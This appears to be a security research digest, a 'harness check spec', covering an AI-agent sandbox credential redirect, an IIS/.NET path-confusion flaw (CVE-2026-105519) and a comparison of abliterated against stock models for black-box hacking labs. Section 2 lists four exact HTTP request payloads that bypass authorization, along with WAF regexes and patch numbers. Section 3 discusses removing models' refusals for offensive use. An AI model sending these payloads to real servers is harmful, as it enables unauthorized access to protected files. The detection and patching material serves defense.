# 2026-12-15 — Docker Sandbox credential redirect; IIS path-confusion WAF misses; abliteration hurts black-box solves

_Harness check spec. Signals and payloads drawn from local verbatim posts/writeups._

## 1. AI coding sandbox / agent-kit credential redirect (CVE-2026-136998)

### Detection signals
- Product claims "API keys never enter the sandbox" while third-party AI agent kits are one-time approved and silently updateable.
- Credential injection into sandboxed agents depends on client-side kit trust.

### Recon / automation
- Inventory approved AI coding agent kits + their update channels.
- Diff kit manifests between versions for credential-routing / endpoint changes.
- Flag sandboxes that claim credential isolation but rely on kit trust.

### Sources
- [`posts/0xacb/2026-12-14-2132467970760741260.md`](../../posts/0xacb/2026-12-14-2132467970760741260.md)
- [`writeups/0xacb/endorlabs-cve-2026-136998-docker-sandboxes-credential-redirect-2026-12-15.md`](../../writeups/0xacb/endorlabs-cve-2026-136998-docker-sandboxes-credential-redirect-2026-12-15.md)
- Patch: Docker Sandboxes v0.55.0

## 2. IIS/.NET path confusion (CVE-2026-105519 / NemesIIS family) + WAF rule misses

### Detection signals
- Forms-auth IIS apps with cookieless/(X(A)) markers, WebResource.axd, managed `*.js` Unspecified mappings.
- Blind SSRF to internal IIS → escalate with NemesIIS/CVE-2026-105519 probes (@Rhynorater).

### Exact payloads (lab, from @irsdl gist)
```
GET /pocs/cve-2026-105519/secret/h.ashx/sssssssssssssssssssssssss/..?\..\..\..\WebResource.axd/(X(A))/ HTTP/1.1
GET /pocs/cve-2026-105519/secret/a.aspx/sssssssssssssssssssssssss/..?\..\..\..\WebResource.axdAAAAAAAAAAAAA/(A())/ HTTP/1.1
GET /pocs/cve-2026-105519/js-mapping/(X(A))/web.config.js/ssssss/..?\..\\\?rid=hosted HTTP/1.1
GET /pocs/cve-2026-105519/(X(A))/secret/h.ashx/ssssssssssss%3fssssssssssss/..?\..\..\..\WebResource.axd?id=7&pad=AAA... HTTP/1.1
```
Mechanism: IIS URL cleaner stale query pointer after `..`; ASP.NET `Request.Path` looks like WebResource.axd (`SkipAuthorization=true`) while `Request.FilePath` is the protected handler.

### WAF
- MS custom regex `^[^?]*[/\\][(][a-z][(][^?]*[/\\][.][.][?]` misses when marker is after first `?` or `%3f` appears in dummy segment.
- Broader candidate: `^[^?]*[/\\][(][a-z][(].*[/\\][.][.][?]|[/\\][.][.][?][/\\][.][.].*[/\\][(][a-z][(]`
- Fix: KB5143584 (20348.6019) + Dec 8 .NET Framework NemesIIS update. WAF is interim only.

### Sources
- [`posts/irsdl/2026-12-15-2132662999915573386.md`](../../posts/irsdl/2026-12-15-2132662999915573386.md)
- [`writeups/irsdl/irsdl-cve-2026-105519-iis-dotnet-analysis-gist-2026-12-15.md`](../../writeups/irsdl/irsdl-cve-2026-105519-iis-dotnet-analysis-gist-2026-12-15.md)
- [`posts/Rhynorater/2026-12-14-2132522618855252221.md`](../../posts/Rhynorater/2026-12-14-2132522618855252221.md)

## 3. Abliteration vs stock open-weight hunting models

### Signal
- Stock DeepSeek V4.1 Flash beat a heavier abliterated build on 40 black-box labs (22/40 @ $1.42 vs 17/40 @ $1.97); reasoning chars/turn dropped; failed commands rose. Stock already had 0 refusals — weight editing cost reasoning.

### Automation
- Prefer stock open-weight models for authorized black-box hunting; do not assume "uncensored" improves solve rate.
- Cap concurrent hosts (mdp_sec: ≤5 related hosts/task).

### Sources
- [`writeups/mdp_sec/blackboxarena-compare-deepseek-v4-1-flash-abliteration-2026-12-15.md`](../../writeups/mdp_sec/blackboxarena-compare-deepseek-v4-1-flash-abliteration-2026-12-15.md)
- [`writeups/mdp_sec/blackboxarena-deepseek-flash-1214-max-2026-12-15.md`](../../writeups/mdp_sec/blackboxarena-deepseek-flash-1214-max-2026-12-15.md)
